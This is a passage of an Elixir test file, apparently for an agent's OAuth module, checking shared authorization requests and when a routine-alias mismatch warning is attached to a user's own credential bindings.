        OAuth.request_oauth_authorization(
          %{
            "provider" => provider,
            "alias" => provider,
            "shared" => true,
            "reason" => "shared group app"
          },
          ctx
        )

      assert Jason.decode!(shared_content)["alias"] == provider
    end

    test "#{provider}: oauth.list_credentials flags routine_alias_mismatch only for caller's unshadowed personal non-canonical binding",
         %{ctx: ctx} do
      provider = @provider
      canonical = "#{provider}-member"
      owner = SalixAgent.OAuthCredentials.acting_for(ctx)
      other_owner = SalixAgent.Principal.encode!({:comma_user, "usr_other"})

      FakeStore.put_state(
        Map.put(FakeStore.get_state(), :bindings, [
          %{
            "provider" => provider,
            "alias" => provider,
            "owner" => owner,
            "enabled" => true,
            "status" => "reauthorization_required"
          },
          %{
            "provider" => provider,
            "alias" => "#{provider}-other",
            "owner" => other_owner,
            "enabled" => true,
            "status" => "active"
          },
          %{
            "provider" => provider,
            "alias" => "#{provider}-shared",
            "owner" => nil,
            "enabled" => true,
            "status" => "active"
          }
        ])
      )

      %{"credentials" => entries} = OAuth.list_oauth_credentials(%{}, ctx) |> Jason.decode!()
      mine = Enum.find(entries, &(&1["alias"] == provider))
      other = Enum.find(entries, &(&1["alias"] == "#{provider}-other"))
      shared = Enum.find(entries, &(&1["alias"] == "#{provider}-shared"))

      assert mine["routine_alias_mismatch"] == true
      assert mine["expected_routine_alias"] == canonical
      assert mine["usable"] == false
      refute Map.has_key?(other, "routine_alias_mismatch")
      refute Map.has_key?(shared, "routine_alias_mismatch")

      # Once canonical binding exists for the same owner (even if disabled/expired),
      # the mismatch warning clears.
      FakeStore.put_state(
        Map.put(FakeStore.get_state(), :bindings, [
          %{
            "provider" => provider,
            "alias" => provider,
            "owner" => owner,
            "enabled" => true,
            "status" => "active"
          },
          %{
            "provider" => provider,
            "alias" => canonical,
            "owner" => owner,
            "enabled" => false,
            "status" => "reauthorization_required"
          }
        ])
      )

      %{"credentials" => cleared} = OAuth.list_oauth_credentials(%{}, ctx) |> Jason.decode!()
      legacy = Enum.find(cleared, &(&1["alias"] == provider))
      refute Map.has_key?(legacy, "routine_alias_mismatch")
      refute Map.has_key?(legacy, "expected_routine_alias")
    end
  end
end
